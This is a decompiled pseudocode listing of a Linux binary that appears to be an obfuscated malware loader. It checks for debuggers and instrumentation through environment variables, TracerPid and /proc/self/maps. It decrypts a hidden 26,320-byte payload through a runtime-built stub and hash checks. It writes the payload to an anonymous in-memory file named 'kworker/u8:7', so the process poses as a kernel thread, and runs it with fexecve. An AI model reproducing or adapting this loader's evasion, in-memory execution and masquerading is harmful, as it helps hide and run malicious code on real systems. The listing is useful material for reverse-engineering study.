// --- Function: .init_proc ---
__int64 (**init_proc())(void)
{
  __int64 (**result)(void); // rax

  result = &_gmon_start__;
  if ( &_gmon_start__ )
    return (__int64 (**)(void))_gmon_start__();
  return result;
}


// --- Function: sub_1020 ---
void sub_1020()
{
  JUMPOUT(0LL);
}


// --- Function: .getenv ---
// attributes: thunk
char *getenv(const char *name)
{
  return getenv(name);
}


// --- Function: .free ---
// attributes: thunk
void free(void *ptr)
{
  free(ptr);
}


// --- Function: .unlink ---
// attributes: thunk
int unlink(const char *name)
{
  return unlink(name);
}


// --- Function: .strncmp ---
// attributes: thunk
int strncmp(const char *s1, const char *s2, size_t n)
{
  return strncmp(s1, s2, n);
}


// --- Function: ._exit ---
// attributes: thunk
void __noreturn _exit(int status)
{
  exit(status);
}


// --- Function: .puts ---
// attributes: thunk
int puts(const char *s)
{
  return puts(s);
}


// --- Function: .write ---
// attributes: thunk
ssize_t write(int fd, const void *buf, size_t n)
{
  return write(fd, buf, n);
}


// --- Function: .fclose ---
// attributes: thunk
int fclose(FILE *stream)
{
  return fclose(stream);
}


// --- Function: .__stack_chk_fail ---
// attributes: thunk
void __noreturn __stack_chk_fail()
{
  _stack_chk_fail();
}


// --- Function: .mmap ---
// attributes: thunk
void *mmap(void *addr, size_t len, int prot, int flags, int fd, __off_t offset)
{
  return mmap(addr, len, prot, flags, fd, offset);
}


// --- Function: .snprintf ---
// attributes: thunk
int snprintf(char *s, size_t maxlen, const char *format, ...)
{
  return snprintf(s, maxlen, format);
}


// --- Function: .lseek ---
// attributes: thunk
__off_t lseek(int fd, __off_t offset, int whence)
{
  return lseek(fd, offset, whence);
}


// --- Function: .fgets ---
// attributes: thunk
char *fgets(char *s, int n, FILE *stream)
{
  return fgets(s, n, stream);
}


// --- Function: .execve ---
// attributes: thunk
int execve(const char *path, char *const argv[], char *const envp[])
{
  return execve(path, argv, envp);
}


// --- Function: .calloc ---
// attributes: thunk
void *calloc(size_t nmemb, size_t size)
{
  return calloc(nmemb, size);
}


// --- Function: .fexecve ---
// attributes: thunk
int fexecve(int fd, char *const argv[], char *const envp[])
{
  return fexecve(fd, argv, envp);
}


// --- Function: .syscall ---
// attributes: thunk
__int64 syscall(__int64 sysno, ...)
{
  return syscall(sysno);
}


// --- Function: .prctl ---
// attributes: thunk
int prctl(int option, ...)
{
  return prctl(option);
}


// --- Function: .malloc ---
// attributes: thunk
void *malloc(size_t size)
{
  return malloc(size);
}


// --- Function: .mkstemp ---
// attributes: thunk
int mkstemp(char *a1)
{
  return mkstemp(a1);
}


// --- Function: .munmap ---
// attributes: thunk
int munmap(void *addr, size_t len)
{
  return munmap(addr, len);
}


// --- Function: .fchmod ---
// attributes: thunk
int fchmod(int fd, __mode_t mode)
{
  return fchmod(fd, mode);
}


// --- Function: .mprotect ---
// attributes: thunk
int mprotect(void *addr, size_t len, int prot)
{
  return mprotect(addr, len, prot);
}


// --- Function: .fopen ---
// attributes: thunk
FILE *fopen(const char *filename, const char *modes)
{
  return fopen(filename, modes);
}


// --- Function: .strstr ---
// attributes: thunk
char *strstr(const char *haystack, const char *needle)
{
  return strstr(haystack, needle);
}


// --- Function: main ---
__int64 __fastcall main(__int64 a1, char **a2, char **a3)
{
  __int64 v3; // rbx
  unsigned int v4; // er14
  __int64 v6; // rcx
  __int64 v7; // rdx
  __int64 v8; // rax
  unsigned __int64 v9; // rax
  __int64 v10; // r8
  char v11; // bl
  _BYTE *v12; // rax
  __int64 v13; // r8
  _BYTE *v14; // rdi
  unsigned __int64 v15; // rax
  char v16; // r9
  __int16 v17; // dx
  unsigned __int64 v18; // rax
  char *v19; // rcx
  unsigned __int64 v20; // rax
  __int64 v21; // rdx
  unsigned __int64 v22; // rax
  _BYTE *v23; // r8
  __int64 i; // rcx
  unsigned __int64 v25; // rdx
  __int64 v26; // rcx
  __int64 j; // rdx
  __int64 v28; // rax
  __int64 v29; // rax
  int v30; // eax
  unsigned __int64 v31; // [rsp+8h] [rbp-60h]
  _BYTE *v32; // [rsp+8h] [rbp-60h]
  __int64 v33; // [rsp+10h] [rbp-58h]
  __int16 v34; // [rsp+1Ch] [rbp-4Ch]
  __int16 v35; // [rsp+20h] [rbp-48h]
  unsigned __int64 v36; // [rsp+28h] [rbp-40h]
  unsigned int v37; // [rsp+30h] [rbp-38h] BYREF
  char **v38; // [rsp+38h] [rbp-30h]
  unsigned __int64 v39; // [rsp+40h] [rbp-28h]
  unsigned __int64 v40; // [rsp+48h] [rbp-20h]
  __int64 v41; // [rsp+50h] [rbp-18h]

  v4 = a1;
  v40 = __readfsqword(0x28u);
  if ( !(unsigned int)sub_16E0(a1, a2, a3) )
  {
    v41 = v3;
    v6 = 0LL;
    v36 = 0x6D6F64656C5F6261LL;
    do
    {
      v7 = byte_2100[v6];
      v8 = v6++;
      v9 = 0xFF51AFD7ED558CCDLL * (v36 ^ (v8 << 8) ^ v7 ^ ((v36 ^ (v8 << 8) ^ v7) >> 33));
      v36 = ((0xC4CEB9FE1A85EC53LL * ((v9 >> 29) ^ v9)) >> 32) ^ (0xC4CEB9FE1A85EC53LL * ((v9 >> 29) ^ v9));
    }
    while ( v6 != 32 );
    if ( (_WORD)v36 == 4919 )
      write(2, "", 0LL);
    v10 = 0LL;
    v35 = 21599;
    while ( 1 )
    {
      v33 = v10;
      v34 = word_2200[v10];
      v31 = ((unsigned __int8)word_2120[v10] ^ (unsigned __int8)(13 * v34)) & 0x7F;
      v11 = (word_2120[v10] ^ (13 * v34)) & 0x7F;
      v12 = malloc(v31 + 16);
      v13 = v33;
      v14 = v12;
      if ( v12 )
      {
        v15 = 0LL;
        v16 = v11 ^ v34;
        while ( v15 < v31 )
        {
          v14[v15] = v15 ^ v16;
          v17 = (unsigned __int8)(v15++ ^ v16);
          v35 += v17 + 8 * v35;
        }
        free(v14);
        v13 = v33;
      }
      v10 = v13 + 1;
      if ( v10 == 105 )
      {
        if ( (v35 & 0xFFF) == 677LL )
          write(2, "", 0LL);
        v37 = v4;
        v38 = a2;
        v18 = v4 ^ 0x4347495F53433030LL;
        if ( a2 )
        {
          v19 = *a2;
          if ( *a2 )
          {
            while ( 1 )
            {
              v21 = (unsigned __int8)*v19;
              if ( !(_BYTE)v21 )
                break;
              ++v19;
              v20 = 0xFF51AFD7ED558CCDLL * (v18 ^ v21 ^ ((v18 ^ v21) >> 33));
              v18 = ((0xC4CEB9FE1A85EC53LL * ((v20 >> 29) ^ v20)) >> 32) ^ (0xC4CEB9FE1A85EC53LL * ((v20 >> 29) ^ v20));
            }
          }
        }
        v22 = 0xFF51AFD7ED558CCDLL * (((v18 ^ 0xC828E315DF4C4712LL) >> 33) ^ v18 ^ 0xC828E315DF4C4712LL);
        v39 = ((0xC4CEB9FE1A85EC53LL * ((v22 >> 29) ^ v22)) >> 32) ^ (0xC4CEB9FE1A85EC53LL * ((v22 >> 29) ^ v22));
        v23 = mmap(0LL, 0x16uLL, 3, 34, -1, 0LL);
        if ( v23 != (_BYTE *)-1LL )
        {
          for ( i = 0LL; i != 22; ++i )
          {
            v25 = ((0x94D049BB133111EBLL
                  * (((0xBF58476D1CE4E5B9LL
                     * (((0xCBADF36E7A997CD5LL - 0x6B2FB644ECCEEE15LL * i) >> 30) ^ (0xCBADF36E7A997CD5LL
                                                                                   - 0x6B2FB644ECCEEE15LL * i))) >> 27) ^ (0xBF58476D1CE4E5B9LL * (((0xCBADF36E7A997CD5LL - 0x6B2FB644ECCEEE15LL * i) >> 30) ^ (0xCBADF36E7A997CD5LL - 0x6B2FB644ECCEEE15LL * i))))) >> 31) ^ (0x94D049BB133111EBLL * (((0xBF58476D1CE4E5B9LL * (((0xCBADF36E7A997CD5LL - 0x6B2FB644ECCEEE15LL * i) >> 30) ^ (0xCBADF36E7A997CD5LL - 0x6B2FB644ECCEEE15LL * i))) >> 27) ^ (0xBF58476D1CE4E5B9LL * (((0xCBADF36E7A997CD5LL - 0x6B2FB644ECCEEE15LL * i) >> 30) ^ (0xCBADF36E7A997CD5LL - 0x6B2FB644ECCEEE15LL * i)))));
            v23[i] = (v25 >> 23) ^ (v25 >> 7) ^ v25 ^ byte_22E0[i] ^ (49 * i - 101) ^ (v25 >> 41);
          }
          v26 = 0xCBF29CE484222325LL;
          for ( j = 0LL; j != 22; ++j )
          {
            v28 = (unsigned __int8)v23[j];
            v29 = v26 ^ v28;
            v26 = 0x100000001B3LL * v29;
          }
          if ( v29 == 0x1E7DAB13A3F2CCA7LL )
          {
            v32 = v23;
            v30 = mprotect(v23, 0x16uLL, 5);
            v23 = v32;
            if ( !v30 )
            {
              ((void (__fastcall *)(unsigned int *, void (__fastcall __noreturn *)(), unsigned __int64))v32)(
                &v37,
                sub_1910,
                v39);
              _exit(119);
            }
          }
          munmap(v23, 0x16uLL);
        }
        _exit(118);
      }
    }
  }
  puts("ok");
  if ( v40 != __readfsqword(0x28u) )
    v41 = v3;
  return 0LL;
}


// --- Function: start ---
// positive sp value has been detected, the output may be wrong!
void __fastcall __noreturn start(__int64 a1, __int64 a2, void (*a3)(void))
{
  __int64 v3; // rax
  int v4; // esi
  __int64 v5; // [rsp-8h] [rbp-8h] BYREF
  char *retaddr; // [rsp+0h] [rbp+0h] BYREF

  v4 = v5;
  v5 = v3;
  _libc_start_main((int (__fastcall *)(int, char **, char **))main, v4, &retaddr, 0LL, 0LL, a3, &v5);
  __halt();
}


// --- Function: sub_1610 ---
char ***sub_1610()
{
  return &environ;
}


// --- Function: sub_1640 ---
__int64 sub_1640()
{
  return 0LL;
}


// --- Function: sub_1680 ---
char ***sub_1680()
{
  char ***result; // rax

  if ( !byte_A018 )
  {
    if ( &_cxa_finalize )
      _cxa_finalize(off_A008);
    result = sub_1610();
    byte_A018 = 1;
  }
  return result;
}


// --- Function: sub_16D0 ---
// attributes: thunk
__int64 sub_16D0()
{
  return sub_1640();
}


// --- Function: sub_16E0 ---
__int64 __fastcall sub_16E0()
{
  __int64 v0; // rbx
  unsigned int v1; // edx
  FILE *v3; // rbx
  int v4; // edx
  FILE *v5; // rbx
  __int64 v6; // rdx
  int v7; // edx
  char *i; // rcx
  unsigned __int8 v9; // al
  __int64 v10; // [rsp+8h] [rbp-2C0h]
  int v11; // [rsp+8h] [rbp-2C0h]
  int v12; // [rsp+8h] [rbp-2C0h]
  char s1[10]; // [rsp+10h] [rbp-2B8h] BYREF
  char v14; // [rsp+1Ah] [rbp-2AEh] BYREF
  char s[520]; // [rsp+B0h] [rbp-218h] BYREF
  unsigned __int64 v16; // [rsp+2B8h] [rbp-10h]
  __int64 v17; // [rsp+2C0h] [rbp-8h]

  v16 = __readfsqword(0x28u);
  prctl(4, 0LL, 0LL, 0LL, 0LL);
  if ( getenv("LD_PRELOAD")
    || getenv("LD_AUDIT")
    || getenv("GCONV_PATH")
    || getenv("ASAN_OPTIONS")
    || getenv("UBSAN_OPTIONS")
    || getenv("RR_TRACE_DIR") )
  {
LABEL_2:
    v1 = 1;
  }
  else
  {
    v17 = v0;
    v3 = fopen("/proc/self/status", "r");
    if ( v3 )
    {
      do
      {
        if ( !fgets(s1, 160, v3) )
        {
          fclose(v3);
          goto LABEL_15;
        }
        v4 = strncmp(s1, "TracerPid:", 0xAuLL);
      }
      while ( v4 );
      for ( i = &v14; *i == 32 || *i == 9; ++i )
        ;
      while ( 1 )
      {
        v9 = *i - 48;
        if ( v9 > 9u )
          break;
        ++i;
        v4 = (char)v9 + 10 * v4;
      }
      v12 = v4;
      fclose(v3);
      if ( v12 )
      {
        v0 = v17;
        goto LABEL_2;
      }
LABEL_15:
      v5 = fopen("/proc/self/maps", "r");
      if ( !v5 )
        goto LABEL_33;
LABEL_16:
      if ( fgets(s, 512, v5) )
      {
        v6 = 0LL;
        while ( 1 )
        {
          v10 = v6;
          if ( strstr(s, (&off_9CC0)[v6]) )
            break;
          v6 = v10 + 1;
          if ( v10 == 7 )
            goto LABEL_16;
        }
        v7 = 1;
      }
      else
      {
        v7 = 0;
      }
      v11 = v7;
      fclose(v5);
      v1 = v11;
      v0 = v17;
    }
    else
    {
LABEL_33:
      v0 = v17;
      v1 = 0;
    }
  }
  if ( v16 != __readfsqword(0x28u) )
    v17 = v0;
  return v1;
}


// --- Function: sub_1910 ---
void __fastcall __noreturn sub_1910(__int64 a1, __int64 a2)
{
  unsigned __int64 v2; // rsi
  const char **v3; // r15
  _BYTE *v4; // rbx
  __int64 v5; // rsi
  __int64 v6; // r8
  __int64 v7; // rdi
  __int64 v8; // rdx
  unsigned __int64 v9; // r15
  int v10; // er9
  unsigned __int64 v11; // r8
  char *v12; // r10
  unsigned __int64 v13; // rax
  unsigned __int64 v14; // rax
  unsigned __int64 v15; // rax
  char v16; // di
  __int64 v17; // rcx
  __int64 i; // rdx
  __int64 v19; // rax
  __int64 v20; // rax
  int v21; // er12
  unsigned __int64 v22; // rbp
  ssize_t v23; // rax
  char **v24; // rbx
  const char *v25; // rax
  __int64 j; // rax
  __int64 v27; // [rsp+0h] [rbp-A8h]
  __int64 v28; // [rsp+8h] [rbp-A0h]
  int v29; // [rsp+14h] [rbp-94h]
  const char **v30; // [rsp+18h] [rbp-90h]
  _BYTE s[136]; // [rsp+20h] [rbp-88h] BYREF

  *(_QWORD *)&s[72] = __readfsqword(0x28u);
  if ( !a1
    || *(_QWORD *)(a1 + 16) != a2
    || (v2 = a2 ^ 0xA7EBA4A4ADDF8D7LL,
        (((0xC4CEB9FE1A85EC53LL
         * (((0xFF51AFD7ED558CCDLL * (v2 ^ (v2 >> 33))) >> 29) ^ (0xFF51AFD7ED558CCDLL * (v2 ^ (v2 >> 33))))) >> 32) ^ (0xC4CEB9FE1A85EC53LL * (((0xFF51AFD7ED558CCDLL * (v2 ^ (v2 >> 33))) >> 29) ^ (0xFF51AFD7ED558CCDLL * (v2 ^ (v2 >> 33)))))) == 1111638594) )
  {
    _exit(117);
  }
  v3 = *(const char ***)(a1 + 8);
  v29 = *(_DWORD *)a1;
  v4 = calloc(1uLL, 0x66D0uLL);
  if ( v4 )
  {
    v30 = v3;
    v5 = 0LL;
    v27 = 0LL;
    do
    {
      v6 = (unsigned __int16)word_2200[v5];
      v7 = (unsigned __int16)word_2120[v5];
      v8 = 251 * v6;
      v9 = v7 + 251 * v6;
      if ( v9 > 0x66D0 )
        goto LABEL_29;
      if ( word_2120[v5] )
      {
        v28 = (unsigned __int16)word_2120[v5];
        v10 = 37 * v6 + 93;
        v11 = 0xB671BECC5A3B9F21LL * v6;
        v12 = (char *)&unk_2300 + v27 - v8;
        do
        {
          v13 = v11;
          v11 -= 0x2917014799A6026DLL;
          v14 = v8
              - 0x604DE39AE16720DBLL
              - 0x5DB4512B69C11BF9LL * (((v13 ^ 0x6783D113160BCE33LL) >> 29) ^ v13 ^ 0x6783D113160BCE33LL);
          v15 = __ROL8__(v14, ((unsigned __int8)v8 & 0x1Fu) + 1) ^ v14;
          v16 = v10 ^ v12[v8];
          v10 += 11;
          v4[v8++] = ((unsigned int)((0x94D049BB133111EBLL * v15) >> 32) >> 5) ^ (-21 * v15) ^ v16 ^ ((0x94D049BB133111EBLL * v15) >> 11);
        }
        while ( v9 != v8 );
        v7 = v28;
      }
      ++v5;
      v27 += v7;
    }
    while ( v5 != 105 );
    if ( v27 == 26320 )
    {
      v17 = 0xCBF29CE484222325LL;
      for ( i = 0LL; i != 26320; ++i )
      {
        v19 = (unsigned __int8)v4[i];
        v20 = v17 ^ v19;
        v17 = 0x100000001B3LL * v20;
      }
      if ( v20 == 0x390F2EBE4215B24DLL )
      {
        v21 = syscall(319LL, "kworker/u8:7", 0LL, v17);
        if ( v21 < 0 )
        {
          *(__m128i *)s = _mm_load_si128((const __m128i *)&xmmword_89D0);
          strcpy(&s[15], "-XXXXXX");
          v21 = mkstemp(s);
          if ( v21 < 0 )
            _exit(113);
          unlink(s);
        }
        v22 = 0LL;
        while ( 1 )
        {
          v23 = write(v21, &v4[v22], 26320 - v22);
          if ( v23 <= 0 )
            break;
          v22 += v23;
          if ( v22 > 0x66CF )
          {
            free(v4);
            lseek(v21, 0LL, 0);
            fchmod(v21, 0x1C0u);
            v24 = (char **)calloc(v29 + 1LL, 8uLL);
            if ( v24 )
            {
              if ( v30 )
              {
                v25 = *v30;
                if ( !*v30 )
                  v25 = "x";
              }
              else
              {
                v25 = "x";
              }
              *v24 = (char *)v25;
              for ( j = 0LL; v29 > (int)++j; v24[j] = (char *)v30[j] )
                ;
              fexecve(v21, v24, environ);
              snprintf(s, 0x40uLL, "/proc/self/fd/%d", (unsigned int)v21);
              execve(s, v24, environ);
              _exit(116);
            }
            _exit(115);
          }
        }
        _exit(114);
      }
    }
LABEL_29:
    free(v4);
  }
  _exit(112);
}


// --- Function: .term_proc ---
void term_proc()
{
  ;
}


